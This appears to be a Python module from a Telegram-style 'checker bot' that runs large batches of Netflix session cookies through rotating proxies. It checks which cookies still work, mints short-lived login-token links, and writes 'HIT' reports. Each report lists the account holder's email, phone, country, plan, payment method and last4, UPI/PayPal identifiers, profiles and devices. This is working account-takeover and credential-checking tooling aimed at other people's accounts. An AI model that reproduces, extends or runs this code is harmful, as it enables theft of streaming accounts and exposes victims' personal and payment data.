"""Batch Netflix checking + result rendering for the checker bot.

The Netflix session work itself is NOT re-implemented here: every
check goes through ``NetflixClient`` from
``~/workspace/netflix-activate/netflix.py`` (``check_session`` for
liveness, ``deep_capture`` for the full account capture). This module
only adds concurrency, progress, and the output files.

A "hit" is a session whose cookies are still alive. For each hit the
full capture is kept: plan, plan price, country, email, phone last4,
member since, next billing, payment type + last4, profile names,
devices.
"""

from __future__ import annotations

import asyncio
import concurrent.futures
import re
import sys
import time
from datetime import datetime, timezone

import classify
import streamcheck as sc
import uiformat

sys.path.insert(0, "/home/hatch/workspace/netflix-activate")
import netflix as nfx  # noqa: E402  (reused, not re-implemented)

# Local concurrency. 40 simultaneous sessions (each mint + 2 capture
# pages, all through the sandbox egress proxy + free pool proxies)
# collapsed into mass ReadTimeouts and a frozen 0/350 (2026-12-10).
# 12 still collapsed on a 294 re-run 13 min after a 300 run
# (2026-12-12 18:19 UTC: 540 capture-page ReadTimeouts, every
# capture empty while Argo minting worked); 8 + a capture retry
# keeps captures full instead of fast-but-empty. The VPS runner
# sets its own concurrency (vps/run_check.py).
DEFAULT_CONCURRENCY = 12  # Netflix cookies rocket 2026-12-15
# Capture retry: a hit whose web capture timed out gets ONE retry
# on a fresh rotating proxy with a longer per-request timeout.
# Argo minting succeeding does NOT fill the capture (the Argo
# account node is token-only in practice), so without this retry a
# throttled bulk run emits all-dash captures as normal hits.
CAPTURE_RETRY_TIMEOUT = 15
# Per-request timeout for the batch checker. Netflix normally answers
# in ~2s; a session that hangs longer is dead weight — fail it fast
# instead of letting it block a worker for the old 30s default.
CHECK_TIMEOUT = 6
# Circuit breaker: if the first CIRCUIT_BREAKER_N completed checks
# are ALL network errors (timeouts / connection failures) with zero
# hits, the network is down — abort the batch instead of grinding
# through every session one timeout at a time. A dead cookie never
# produces a transport error, so 10 transport failures in a row
# cannot be 10 dead cookies.
CIRCUIT_BREAKER_N = 10
# Hard bound on one session's check (a check_one that never returns
# — e.g. a request without a timeout — is killed at this age and
# counted as a network failure). check_one's own worst case is
# mint (10s) + capture (10s) + fallback (10s+10s) + retries, so 90s
# is generous and never cuts a healthy check short.
TASK_TIMEOUT_S = 90
# Hard bound on the whole batch (results or a clear failure, never
# an indefinite hang).
BATCH_MAX_S = 600

# Transport-exception names / fragments that prove a failure was
# the NETWORK, not a dead cookie. Matched against check error
# strings (which carry the exception type name).
_NETWORK_MARKERS = (
    "ReadTimeout", "ConnectTimeout", "Timeout", "ConnectionError",
    "ProxyError", "SSLError", "ChunkedEncodingError",
    "Failed to establish a new connection",
    "Name or service not known",
    "Temporary failure in name resolution",
    "Network is unreachable", "unreachable",
)


def _is_network_error(error):
    """True when an error string describes a transport failure."""
    text = str(error or "")
    return any(marker in text for marker in _NETWORK_MARKERS)


def _network_error_result(error):
    """A failed check_one result flagged as a network failure."""
    return {"hit": False, "capture": None, "error": error,
            "network_error": True}


def _dead_result(error):
    """A failed check_one result flagged as a dead cookie."""
    return {"hit": False, "capture": None, "error": error,
            "network_error": False}


def _plan_is_unknown(capture):
    """True when a hit has no readable plan (free / unknown account)."""
    plan = (capture or {}).get("plan")
    if plan is None:
        return True
    plan = str(plan).strip().lower()
    return plan in ("", "unknown", "—", "none", "free")


def _safe_fetch_nftoken(cookies, proxies=None):
    """fetch_nftoken guarded so a raise becomes a transient failure.

    Used as the mint branch of check_one's parallel run — never let
    one session raise out of its worker thread. The mint's own
    network_error flag is preserved (a transport failure is not a
    dead cookie).
    """
    try:
        return nfx.fetch_nftoken(
            cookies, timeout=CHECK_TIMEOUT, proxies=proxies)
    except Exception as exc:  # never let one session kill the batch
        return {"ok": False, "detail": "mint failed: %s"
                % type(exc).__name__, "dead": False,
                "network_error": True, "transport_error": True}


def _get_proxies():
    """The configured checker proxy (dict) or None for direct.

    Lazily imported so checker.py stays importable without the
    proxy module (e.g. unit tests that stub it); on the VPS the
    pool/env are absent, so this is None and checks run direct.
    """
    try:
        import proxyconf
        return proxyconf.get_rotating_proxy_dict()
    except Exception:
        return None


def _mark_proxy_bad(proxies):
    try:
        import proxyconf
        url = (proxies or {}).get("https") or (proxies or {}).get("http")
        if url:
            proxyconf.mark_proxy_bad(url)
    except Exception:
        pass


def _capture_is_empty(capture):
    """True when a capture carries no account data at all.

    The all-dash hit (2026-12-12): mint ok, both capture pages
    ReadTimeout, Argo account token-only — email/plan/country/
    payment/phone/profiles all missing. Such a capture must be
    retried, then flagged capture_failed, never emitted silently
    as a normal full hit.
    """
    cap = capture or {}
    pay = cap.get("payment") or {}
    core = (cap.get("email"), cap.get("plan"), cap.get("country"),
            cap.get("membership_status"), cap.get("phone"),
            pay.get("type"), pay.get("method"), pay.get("last4"),
            pay.get("identifier"), cap.get("payment_identifier"),
            cap.get("profiles"))
    return not any(core)


def check_one(cookies: dict) -> dict:
    """Check ONE session synchronously (runs in a worker thread).

    Two-phase for bulk speed (2026-12-10: 1/117 in 39s): phase 1 is
    ONE Argo mint call — it proves liveness, returns the token/links
    and account fields, and a dead cookie costs just that call.
    Phase 2 (web deep_capture: browse + account pages) runs ONLY
    for hits. The old parallel mint+capture fired 3 requests for
    every dead session too, congesting the single pool proxy into
    mass ReadTimeouts. Each session also gets its OWN rotating pool
    proxy (see proxyconf.get_rotating_proxy_dict).
    """
    proxies = _get_proxies()
    client = nfx.NetflixClient(cookies, timeout=CHECK_TIMEOUT,
                               proxies=proxies, retries=0)
    res = _safe_fetch_nftoken(cookies, proxies)
    if not res.get("ok") and not res.get("dead"):
        # Transient mint failure: ONE retry on a fresh proxy —
        # every valid account must get a token (user: always tokens).
        proxies2 = _get_proxies()
        res2 = _safe_fetch_nftoken(cookies, proxies2)
        if res2.get("ok") or res2.get("dead"):
            res, proxies = res2, proxies2
            client = nfx.NetflixClient(cookies, timeout=CHECK_TIMEOUT,
                                       proxies=proxies, retries=0)
    if res.get("transport_error"):
        # Both mint attempts died at transport level (timeout /
        # connect): the route is down, deep_capture through the same
        # egress would only burn another ~13s per session and delay
        # progress + the circuit breaker. Fail fast as network.
        _mark_proxy_bad(proxies)
        return _network_error_result(
            res.get("detail") or "network unreachable")
    if res.get("dead"):
        return _dead_result(res.get("detail") or "session dead")
    token_error = None
    if not res.get("ok"):
        token_error = res.get("detail") or "token mint failed"
    # Phase 2: enrich hits (or decide liveness when mint transient).
    try:
        capture = client.deep_capture()
    except Exception as exc:
        capture = {"alive": bool(res.get("ok")),
                   "error": "capture failed: %s" % type(exc).__name__}
    if res.get("ok") and (not capture.get("alive")
                          or _capture_is_empty(capture)):
        # Mint proved it alive but the web capture came back empty
        # (bulk ReadTimeout collapse, 2026-12-12: 294/294 all-dash
        # captures, tokens fine). Argo carries no account fields to
        # fall back on, so retry the capture ONCE on a fresh proxy
        # with a longer timeout before giving up on the fields.
        _mark_proxy_bad(proxies)
        time.sleep(1)
        try:
            retry_client = nfx.NetflixClient(
                cookies, timeout=CAPTURE_RETRY_TIMEOUT,
                proxies=_get_proxies(), retries=1)
            retry = retry_client.deep_capture()
        except Exception as exc:
            retry = {"alive": False,
                     "error": "capture retry failed: %s"
                              % type(exc).__name__}
        if not _capture_is_empty(retry):
            # Mint already proved liveness; keep whatever fields
            # the retry read even if browse still timed out.
            retry["alive"] = True
            capture = retry
        elif _capture_is_empty(capture) and _capture_is_empty(retry):
            # Still nothing: keep the hit (token is real) but flag
            # it loudly instead of an all-dash normal capture.
            reason = (retry.get("detail") or retry.get("error")
                      or capture.get("detail")
                      or capture.get("error")
                      or "account pages unreachable")
            capture = {"alive": True, "capture_failed": True,
                       "capture_error": reason}
    if not capture.get("alive"):
        if res.get("ok"):
            # Mint proved it alive; web pages unreachable/dead-looking
            # must not kill the hit — deliver token + flagged capture.
            capture = {"alive": True, "capture_failed": True,
                       "capture_error": capture.get("detail")
                       or capture.get("error")
                       or "account pages unreachable"}
        elif capture.get("network_error"):
            return _network_error_result(
                capture.get("detail") or "account pages unreachable")
        else:
            return _dead_result("session dead on web check")
    if res.get("ok"):
        capture["links"] = nfx.build_nftoken_links(res["token"])
        capture["token_expires"] = res.get("expires_text")
        argo_acct = res.get("account") or {}
        # Payment subfields merge individually: web may know the
        # method while Argo knows the UPI/PayPal identifier (or
        # vice versa) — neither may silently drop the other.
        _wpay = capture.get("payment") or {}
        _apay = argo_acct.get("payment") or {}
        for _k, _v in _apay.items():
            if _v and not _wpay.get(_k):
                _wpay[_k] = _v
        if _wpay:
            capture["payment"] = _wpay
        if not capture.get("payment_identifier"):
            capture["payment_identifier"] = (
                _wpay.get("identifier")
                or argo_acct.get("payment_identifier"))
        for key, val in argo_acct.items():
            if val is None or val == [] or val == {}:
                continue
            cur = capture.get(key)
            if cur is None or cur == [] or cur == {} or (
                    isinstance(cur, dict) and not any(cur.values())):
                capture[key] = val
    elif token_error:
        capture["token_error"] = token_error
    capture["cookies"] = dict(cookies)
    capture.setdefault("profiles", [])
    capture.setdefault("devices", [])
    return {"hit": True, "capture": capture, "error": None}

async def run_batch(sessions, concurrency=DEFAULT_CONCURRENCY,
                    progress_cb=None, check_fn=None, filter_free=False,
                    stop_flag=None):
    """Check all sessions concurrently.

    ``check_fn`` is the sync per-session check (default: check_one);
    it is injectable so tests can use a fake. ``progress_cb`` is
    called as ``progress_cb(done, total, hits, failed, filtered)``
    after each completion. ``filter_free`` drops hits whose plan is
    unknown (free accounts) and counts them as ``filtered`` instead
    of hits. ``stop_flag`` is a mutable [bool] the caller sets to
    stop the batch early (partial results are returned).

    Speed: the work runs in a dedicated ThreadPoolExecutor sized to
    ``concurrency``. ``asyncio.to_thread`` uses the loop's default
    executor, which on this box only has ~6 workers — that was the
    real bottleneck (20 "concurrent" checks were really 6).

    Resilience (the ReadTimeout fix — the batch must never hang at
    0/N): every session is bounded by TASK_TIMEOUT_S (a check that
    never returns is killed and counted as a network failure); a
    session whose failure was a NETWORK error (timeout / connection
    failure, never a dead cookie) is retried ONCE; and the circuit
    breaker aborts the whole batch as soon as the first
    CIRCUIT_BREAKER_N completed checks are ALL network errors with
    zero hits — that means the network is down, and grinding through
    the remaining sessions one timeout at a time would only waste
    minutes. The whole batch is also bounded by BATCH_MAX_S.

    Returns {"hits": [...], "failed": int, "filtered": int,
    "total": int, "elapsed_s": float, "stopped": bool,
    "aborted": bool, "reason": str|None, "network_errors": int}
    where each hit is the check_one result dict. ``aborted`` is True
    only when the circuit breaker tripped ("network_unreachable")
    or the batch deadline hit ("batch_timeout") — in both cases the
    sessions were NOT proven dead.
    """
    check_fn = check_fn or check_one
    total = len(sessions)
    loop = asyncio.get_running_loop()
    state = {"done": 0, "hits": 0, "failed": 0, "filtered": 0,
             "results": [], "network_errors": 0,
             "first_net": 0, "first_other": 0}
    started = time.time()
    ctl = {"stopped": False, "aborted": False, "reason": None,
           "next": 0}
    executor = concurrent.futures.ThreadPoolExecutor(
        max_workers=max(1, int(concurrency)),
        thread_name_prefix="nfcheck")

    def _report_progress():
        if progress_cb is not None:
            try:
                progress_cb(state["done"], total,
                            state["hits"], state["failed"],
                            state["filtered"])
            except Exception:
                pass

    async def _attempt(cookies):
        # wait_for starts when a worker actually picks the session
        # up — NOT at submit time. Submitting all 350 at once made
        # queued sessions "time out" after TASK_TIMEOUT_S before
        # they ever ran (frozen 0/350, 2026-12-10).
        fut = loop.run_in_executor(executor, check_fn, cookies)
        try:
            res = await asyncio.wait_for(fut, TASK_TIMEOUT_S)
        except asyncio.TimeoutError:
            return _network_error_result(
                "check timed out after %ds" % TASK_TIMEOUT_S)
        except Exception as exc:  # noqa: BLE001
            return {"hit": False, "capture": None,
                    "error": "check failed: %s" % type(exc).__name__,
                    "network_error": False}
        return res or {"hit": False, "capture": None,
                       "error": "empty check result",
                       "network_error": False}

    async def _worker():
        while not ctl["aborted"] and not ctl["stopped"]:
            if stop_flag and stop_flag[0]:
                ctl["stopped"] = True
                return
            if time.time() - started > BATCH_MAX_S:
                ctl["stopped"] = True
                ctl["aborted"] = True
                ctl["reason"] = "batch_timeout"
                return
            idx = ctl["next"]
            if idx >= total:
                return
            ctl["next"] += 1
            res = await _attempt(sessions[idx])
            if ctl["aborted"]:
                return  # breaker tripped while in flight: discard
            # Circuit breaker counts FIRST attempts: if the first
            # CIRCUIT_BREAKER_N sessions all fail at transport level
            # with zero hits/other verdicts, the network is down —
            # abort now instead of retrying each one first (that
            # hid all progress for ~1 min).
            if not res.get("hit") and res.get("network_error"):
                state["first_net"] += 1
                if (state["first_net"] >= CIRCUIT_BREAKER_N
                        and state["first_other"] == 0
                        and state["hits"] == 0):
                    ctl["aborted"] = True
                    ctl["reason"] = "network_unreachable"
                    # Count every first-attempt network failure
                    # (incl. in-flight ones) as failed: they were
                    # proven unreachable, just never retried.
                    delta = (state["first_net"]
                             - state["network_errors"])
                    state["done"] += delta
                    state["failed"] += delta
                    state["network_errors"] += delta
                    _report_progress()
                    return
                # One retry for a NETWORK failure (transient timeout
                # must not lose a live account). Progress is
                # reported before the retry so the bar visibly moves.
                _report_progress()
                res = await _attempt(sessions[idx])
                if ctl["aborted"]:
                    return
            else:
                state["first_other"] += 1
            state["done"] += 1
            if res.get("network_error"):
                state["network_errors"] += 1
            if res.get("hit"):
                if filter_free and _plan_is_unknown(
                        res.get("capture")):
                    state["filtered"] += 1
                else:
                    state["hits"] += 1
                    state["results"].append(res)
            else:
                state["failed"] += 1
            _report_progress()

    try:
        workers = [asyncio.ensure_future(_worker())
                   for _ in range(max(1, min(int(concurrency),
                                             total or 1)))]
        if workers:
            await asyncio.gather(*workers, return_exceptions=True)
    finally:
        executor.shutdown(wait=False, cancel_futures=True)
    return {"hits": state["results"], "failed": state["failed"],
            "filtered": state["filtered"], "total": total,
            "elapsed_s": time.time() - started,
            "stopped": ctl["stopped"],
            "aborted": ctl["aborted"], "reason": ctl["reason"],
            "stopped": ctl["stopped"],
            "network_errors": state["network_errors"]}


def _mint_one(cookies):
    """Mint one nftoken synchronously (runs in a worker thread).

    Returns {"ok", "token"|None, "links"|None, "expires_text"|None,
    "error"|None, "network_error": bool}. A transport failure is
    flagged network_error (never a dead cookie); a 401/403 rejection
    is a dead cookie.
    """
    try:
        res = nfx.fetch_nftoken(cookies, timeout=CHECK_TIMEOUT,
                                proxies=_get_proxies())
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "token": None, "links": None,
                "expires_text": None,
                "error": "mint failed: %s" % type(exc).__name__,
                "network_error": True}
    if res.get("ok"):
        return {"ok": True, "token": res["token"],
                "links": nfx.build_nftoken_links(res["token"]),
                "expires_text": res.get("expires_text"),
                "error": None, "network_error": False}
    return {"ok": False, "token": None, "links": None,
            "expires_text": None,
            "error": res.get("detail") or "mint failed",
            "network_error": bool(res.get("network_error"))}


async def mint_tokens(sessions, concurrency=DEFAULT_CONCURRENCY,
                      progress_cb=None, mint_fn=None,
                      stop_flag=None):
    """Mint an nftoken for EVERY session (the /nftoken bulk flow).

    ``mint_fn`` is the sync per-session mint (default: _mint_one);
    it is injectable so tests can use a fake. ``progress_cb`` is
    called as ``progress_cb(done, total, minted, failed)`` after
    each completion. Same resilience as run_batch: per-task timeout
    (TASK_TIMEOUT_S), one retry for network errors, circuit breaker
    on the first CIRCUIT_BREAKER_N all-network-error completions
    with zero minted, and the BATCH_MAX_S deadline.

    Returns {"results": [...], "minted": int, "failed": int,
    "total": int, "elapsed_s": float, "aborted": bool,
    "reason": str|None, "network_errors": int} where each result is
    _mint_one's dict plus "index" (the session number, 0-based).
    Sessions that fail to mint get their verdict in the results —
    never a crash, never a silent skip.
    """
    mint_fn = mint_fn or _mint_one
    total = len(sessions)
    loop = asyncio.get_running_loop()
    state = {"done": 0, "minted": 0, "failed": 0, "network_errors": 0,
             "results": [], "first_net": 0, "first_other": 0}
    started = time.time()
    ctl = {"aborted": False, "reason": None, "next": 0,
           "stopped": False}
    executor = concurrent.futures.ThreadPoolExecutor(
        max_workers=max(1, int(concurrency)),
        thread_name_prefix="nfmint")

    def _report_progress():
        if progress_cb is not None:
            try:
                progress_cb(state["done"], total,
                            state["minted"], state["failed"])
            except Exception:
                pass

    async def _attempt(cookies):
        fut = loop.run_in_executor(executor, mint_fn, cookies)
        try:
            res = await asyncio.wait_for(fut, TASK_TIMEOUT_S)
        except asyncio.TimeoutError:
            res = {"ok": False, "token": None, "links": None,
                   "expires_text": None,
                   "error": "mint timed out after %ds" % TASK_TIMEOUT_S,
                   "network_error": True}
        except Exception as exc:  # noqa: BLE001
            res = {"ok": False, "token": None, "links": None,
                   "expires_text": None,
                   "error": "mint failed: %s" % type(exc).__name__,
                   "network_error": False}
        res = dict(res or {})
        res.setdefault("network_error", False)
        return res

    async def _worker():
        while not ctl["aborted"]:
            if stop_flag and stop_flag[0]:
                ctl["stopped"] = True
                return
            if time.time() - started > BATCH_MAX_S:
                ctl["aborted"] = True
                ctl["reason"] = "batch_timeout"
                return
            idx = ctl["next"]
            if idx >= total:
                return
            ctl["next"] += 1
            res = await _attempt(sessions[idx])
            if ctl["aborted"]:
                return
            if not res.get("ok") and res.get("network_error"):
                state["first_net"] += 1
                if (state["first_net"] >= CIRCUIT_BREAKER_N
                        and state["first_other"] == 0
                        and state["minted"] == 0):
                    ctl["aborted"] = True
                    ctl["reason"] = "network_unreachable"
                    delta = (state["first_net"]
                             - state["network_errors"])
                    state["done"] += delta
                    state["failed"] += delta
                    state["network_errors"] += delta
                    _report_progress()
                    return
                _report_progress()
                res = await _attempt(sessions[idx])
                if ctl["aborted"]:
                    return
            else:
                state["first_other"] += 1
            res["index"] = idx
            state["done"] += 1
            if res.get("network_error"):
                state["network_errors"] += 1
            if res.get("ok"):
                state["minted"] += 1
            else:
                state["failed"] += 1
            state["results"].append(res)
            _report_progress()

    try:
        workers = [asyncio.ensure_future(_worker())
                   for _ in range(max(1, min(int(concurrency),
                                             total or 1)))]
        if workers:
            await asyncio.gather(*workers, return_exceptions=True)
    finally:
        executor.shutdown(wait=False, cancel_futures=True)
    state["results"].sort(key=lambda r: (r.get("index") is None,
                                         r.get("index") or 0))
    return {"results": state["results"], "minted": state["minted"],
            "failed": state["failed"], "total": total,
            "elapsed_s": time.time() - started,
            "aborted": ctl["aborted"], "reason": ctl["reason"],
            "network_errors": state["network_errors"]}


def render_mint_results(results, filename):
    """Plain-text results file for a bulk /nftoken mint.

    One block per session: the token + PC / Phone / TV / Login links
    with the expiry for the minted ones, the verdict for the failed
    ones. Tokens are short-lived (~1 hour) — the file says so.
    """
    from datetime import datetime, timezone
    now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    minted = sum(1 for r in results if r.get("ok"))
    out = [
        "Netflix NF Token Results",
        "=" * 60,
        "Generated: %s" % now,
        "Source: %s" % (filename or "upload"),
        "Checked: %d  •  Minted: %d  •  Failed: %d"
        % (len(results), minted, len(results) - minted),
        "Tokens are short-lived (~1 hour) — use the links today, "
        "and don't share them (anyone with a link signs into the "
        "account).",
        "=" * 60,
        "",
    ]
    for res in results:
        idx = res.get("index")
        num = (idx + 1) if isinstance(idx, int) else "?"
        if res.get("ok"):
            links = res.get("links") or {}
            out.append("[#%s] MINTED — session %s" % (num, num))
            out.append("  Expires: %s"
                       % (res.get("expires_text") or "today"))
            for label, key in (("PC", "desktop"), ("Phone", "phone"),
                               ("TV", "tv"), ("Login", "login")):
                if links.get(key):
                    out.append("  %s: %s" % (label, links[key]))
        else:
            continue  # failed counted in header only
        out.append("")
    return "\n".join(out)


# ---------------------------------------------------------------- formatting
def format_progress(done, total, hits, failed, filtered=0,
                    elapsed_s=None, last_hits=None,
                    on_hold=0, expired=0):
    """Netflix bulk progress: Mohamad's exact boxed format.

    Filtered (free-plan hits skipped) shows as Free; failed
    shows as Bad. Nothing more.
    """
    return uiformat.progress_card(
        "Netflix", done, total, hits=hits, bad=failed,
        free=filtered, errors=0, elapsed_s=elapsed_s,
        last_hits=last_hits, on_hold=on_hold,
        expired=expired)

def format_mint_progress(done, total, minted, failed):
    """Progress text for a bulk /nftoken mint (HTML)."""
    return ("<b>%s Minting tokens…</b>\n"
            "%s\n"
            "%s %d/%d  •  🔑 Minted: %d  •  ❌ Failed: %d"
            % (uiformat.pe("key", "🔑"),
               uiformat.progress_bar(done, total),
               uiformat.spinner(done), done, total, minted, failed))


def format_network_abort(total, failed, elapsed_s):
    """The circuit-breaker message (HTML): the network is down.

    Shown instead of a batch summary when run_batch / mint_tokens
    aborted with reason "network_unreachable". The sessions were
    NOT proven dead — the check must be retried when the network
    is back.
    """
    return ("<b>%s Network unreachable right now</b>\n"
            "──────────────────\n"
            "The first %d session(s) all failed at the network level "
            "(timeouts / connection failures) — the network is down, "
            "so the batch was stopped after %.0fs instead of grinding "
            "through all %d sessions one timeout at a time.\n\n"
            "No session was proven dead. Try again when the network "
            "is back."
            % (uiformat.pe("warning", "⚠️"), failed, elapsed_s, total))


def format_batch_summary(total, hits, failed, elapsed_s, filtered=0,
                         stopped=False, note=None,
                         categories=None):
    """Final 'Batch Complete' text for the progress message (HTML).

    Bold header, divider, and a monospace stats table — the same
    rich style as the capture cards. ``note`` is an optional footer
    line (e.g. "Checked locally — the VPS was unreachable").
    """
    head = "Stopped early" if stopped else "Batch Complete"
    icon = uiformat.pe("warning", "⚠️") if stopped else uiformat.pe(
        "stats", "📊")
    text = ("<b>%s %s</b>\n"
            "──────────────────\n"
            "<pre>%s</pre>"
            % (icon, head, uiformat.table_block(
                [("Checked", "%d/%d" % (total, total))]
                + ([("✅ Hits", str(categories.get("hit", 0))),
                    ("🆓 Free", str(categories.get("free", 0))),
                    ("⏸ On-Hold",
                     str(categories.get("on_hold", 0))),
                    ("⌛ Expired",
                     str(categories.get("expired", 0))),
                    ("❌ Bad", str(categories.get("bad", 0))),
                    ("🔵 Retrying",
                     str(categories.get("retrying", 0)))]
                   if categories else
                   [("Hits", str(hits)),
                    ("Failed", str(failed)),
                    ("Filtered", str(filtered))])
                + [("Took", "%.0fs" % elapsed_s)])))
    if note:
        text += "\n\nℹ️ %s" % uiformat.safe(note)
    return text


def _fmt(value, default="—"):
    if value is None or value == "":
        return default
    # Page text can carry lone surrogates (unpaired emoji / bad
    # escapes) that crash UTF-8 encoding when the results file is
    # written — drop them here so every rendered value is safe.
    text = str(value)
    if any(m in text for m in ("Ã", "â€", "ðŸ")):
        try:
            text = text.encode("latin-1").decode("utf-8")
        except (UnicodeEncodeError, UnicodeDecodeError):
            pass
    return text.encode("utf-8", errors="replace").decode("utf-8")


def _payment_identifier(capture):
    """UPI/PayPal/wallet handle from any capture shape, or None."""
    pay = (capture or {}).get("payment") or {}
    ident = pay.get("identifier") or capture.get("payment_identifier")
    if ident:
        return str(ident)
    # Older/Argo shapes: the handle may only live in the display
    # or source-detail string ("PayPal ho***@gmail.com").
    for text in (capture.get("payment_display"),
                 capture.get("payment_source_detail"),
                 capture.get("payment_source")):
        if text and "@" in str(text):
            m = re.search(
                r"[\w][\w.*•·+\-]{0,63}@[\w][\w.\-]{0,63}",
                str(text))
            if m:
                return m.group(0)
    return None


def _payment_label(capture):
    """Method + identifier for card/file/pipe, e.g.
    "UPI / PhonePe (q•••@axl)", "PayPal (ho***@gmail.com)",
    "MASTERCARD CC •••• 0992", "None (no payment method on file)".
    """
    pay = (capture or {}).get("payment") or {}
    ident = _payment_identifier(capture)
    source = capture.get("payment_source")
    if ident:
        if source and ident in str(source):
            return str(source)
        if source and not str(source).startswith("None ("):
            return nfx.compose_payment_source(str(source), ident)
        base = " ".join(str(x) for x in
                        (pay.get("type"), pay.get("method")) if x)
        return "%s (%s)" % (base, ident) if base else ident
    if pay.get("last4"):
        return "%s %s •••• %s" % (
            _fmt(pay.get("type")), _fmt(pay.get("method"), ""),
            _fmt(pay.get("last4")))
    if source:
        return str(source)
    if pay.get("type") or pay.get("method"):
        return " ".join(str(x) for x in
                        (pay.get("type"), pay.get("method")) if x)
    return _fmt(capture.get("payment_display"))


def format_hit_block(capture, idx):
    """One HIT block for the results file (full capture + login links).

    The links are the nftoken login links (PC / Phone / TV / Login)
    minted for this hit — the token is short-lived (~1h), so the
    block also carries its expiry. Extra Argo fields (verified,
    free trial, on hold, profile count) are shown when present.
    """
    pay = capture.get("payment") or {}
    devices = capture.get("devices") or []
    profiles = capture.get("profiles") or []
    cookies = capture.get("cookies") or {}
    links = capture.get("links") or {}
    lines = [
        "=" * 50 + " HIT #%d " % idx + "=" * 50,
        "",
        "👤 Account Details:",
    ]
    if capture.get("capture_failed") or _capture_is_empty(capture):
        # Never a silent all-dash capture: say the capture fetch
        # failed (token still minted) and to recheck after cooldown.
        lines.append(
            "  • Capture: FAILED — %s (login token minted; "
            "recheck this account after a cooldown)"
            % _fmt(capture.get("capture_error"),
                   "account pages unreachable"))
    lines += [
        "  • Email: %s" % _fmt(capture.get("email")),
        "  • Name: %s" % _fmt(capture.get("account_name")
                               or capture.get("name")),
        "  • Status: %s" % _fmt(
            capture.get("hold_status")
            or capture.get("membership_status")),
        "  • Country: %s" % _fmt(capture.get("country")),
        "  • Plan: %s%s" % (_fmt(capture.get("plan")),
                            " (ON HOLD)" if capture.get("hold_status")
                            else ""),
        "  • Price: %s" % _fmt(capture.get("plan_price")),
        "  • Quality: %s" % _fmt(capture.get("quality")
                                  or capture.get("video_quality")),
        "  • Streams: %s" % _fmt(capture.get("max_streams")),
        "  • Member Since: %s" % _fmt(capture.get("member_since")),
        "  • Next Billing: %s" % _fmt(capture.get("next_billing")),
        "  • Paid Through / Last Payment: %s" % _fmt(
            capture.get("paid_through") or capture.get("last_payment")),
        "  • Auto Renewal: %s" % _fmt(capture.get("auto_renewal")),
        "  • Language: %s" % _fmt(capture.get("language")),
        "  • Household: %s" % _fmt(capture.get("household")),
        "  • Payment: %s" % _payment_label(capture),
        "  • Payment Display: %s" % _fmt(
            capture.get("payment_display")),
        "  • Payment Identifier: %s" % _fmt(
            _payment_identifier(capture)),
        "  • Payment Source: %s" % _fmt(
            _payment_label(capture)
            if _payment_identifier(capture)
            else capture.get("payment_source")),
        "  • Last Cash Payment: %s" % _fmt(
            capture.get("last_cash_payment")),
        "  • Age Verified: %s" % _fmt(capture.get("age_verified")),
        "  • Phone: %s" % _fmt(
            capture.get("phone")
            or ("None on file"
                if capture.get("phone_on_file") is False else None)),
        "  • Extra Member: %s" % _fmt(capture.get("extra_members")),
        "  • Profiles: %s" % (", ".join(profiles) if profiles
                               else _fmt(capture.get("num_profiles"))),
    ]
    _cc = capture.get("cc_list") or (
        ["%s-%s" % (pay.get("type") or "Card", pay["last4"])]
        if pay.get("last4") else [])
    lines += [
        "  • Country: %s" % _fmt(capture.get("country")),
        "  • memberPlan: %s" % _fmt(capture.get("plan")),
        "  • UserOnHold: %s" % _fmt(
            capture.get("is_on_hold")
            if capture.get("is_on_hold") is not None
            else bool(capture.get("hold_status"))),
        "  • membershipStatus: %s" % _fmt(
            capture.get("membership_status")),
        "  • maxStreams: %s" % _fmt(capture.get("max_streams")),
        "  • videoQuality: %s" % _fmt(
            capture.get("video_quality") or capture.get("quality")),
        "  • connectedProfiles: %s" % (
            len(profiles) if profiles
            else _fmt(capture.get("num_profiles"))),
        "  • hasExtraMember: %s" % _fmt(
            bool(capture.get("extra_members"))
            if isinstance(capture.get("extra_members"), (int, bool))
            else capture.get("extra_members")),
        "  • phoneNumber: %s" % _fmt(
            capture.get("phone")
            or ("None on file"
                if capture.get("phone_on_file") is False else None)),
        "  • isVerified: %s" % _fmt(
            capture.get("identity_verified")),
        "  • countryCode: %s" % _fmt(capture.get("country")),
        "  • emailVerified: %s" % _fmt(
            capture.get("email_verified")),
        "  • memberSince: %s" % _fmt(capture.get("member_since")),
        "  • NextBillingDate: %s" % _fmt(
            capture.get("next_billing")),
        "  • paymentMethod: %s" % _fmt(_payment_label(capture)),
        "  • last4: %s" % _fmt(pay.get("last4")),
        "  • TotalCC: %d" % len(_cc),
        "  • CC: %s" % (", ".join(_cc) if _cc else "—"),
        "  • Mail: %s" % _fmt(capture.get("email")),
    ]
    for _em in (capture.get("extra_member_details") or []):
        lines.append("  • Extra Member Detail: %s | %s | %s" % (
            _fmt(_em.get("email")), _fmt(_em.get("name")),
            _fmt(_em.get("status"))))
    # Parsed-but-previously-unrendered fields: show when Netflix
    # actually returned them (never fabricated, no clutter rows).
    if capture.get("has_ads") is not None:
        lines.append("  • Ads: %s" % capture["has_ads"])
    if capture.get("currency"):
        lines.append("  • Currency: %s" % capture["currency"])
    if capture.get("cancel_status") or capture.get("cancel_date"):
        lines.append("  • Cancellation: %s (ends %s)" % (
            _fmt(capture.get("cancel_status")),
            _fmt(capture.get("cancel_date"))))
    if capture.get("service_end_reason"):
        lines.append("  • Service End Reason: %s"
                     % capture["service_end_reason"])
    if capture.get("payment_history_available") is not None:
        lines.append("  • Payment History Available: %s"
                     % capture["payment_history_available"])
    if capture.get("email_verified") is not None:
        lines.append("  • Email Verified: %s" % capture["email_verified"])
    if capture.get("membership_status"):
        lines.append("  • Membership: %s" % capture["membership_status"])
    if capture.get("hold_status"):
        lines.append("  • On Hold: %s" % capture["hold_status"])
    if capture.get("free_trial") is not None:
        lines.append("  • Free Trial: %s" % capture["free_trial"])
    if capture.get("is_test_account") is not None:
        lines.append("  • Test Account: %s" % capture["is_test_account"])
    if capture.get("is_kids") is not None:
        lines.append("  • Kids Account: %s" % capture["is_kids"])
    if capture.get("is_dvd") is not None:
        lines.append("  • DVD: %s" % capture["is_dvd"])
    if devices:
        lines.append("  • Devices:")
        for dev in devices:
            lines.append("      - %s%s (last active: %s, download: %s)" % (
                _fmt(dev.get("name")),
                (" [%s]" % dev["type"]) if dev.get("type") else "",
                _fmt(dev.get("last_active")),
                _fmt(dev.get("most_recent_download"))))
    else:
        lines.append("  • Devices: %s" % (
            "None listed"
            if capture.get("devices_listed") is False else "—"))
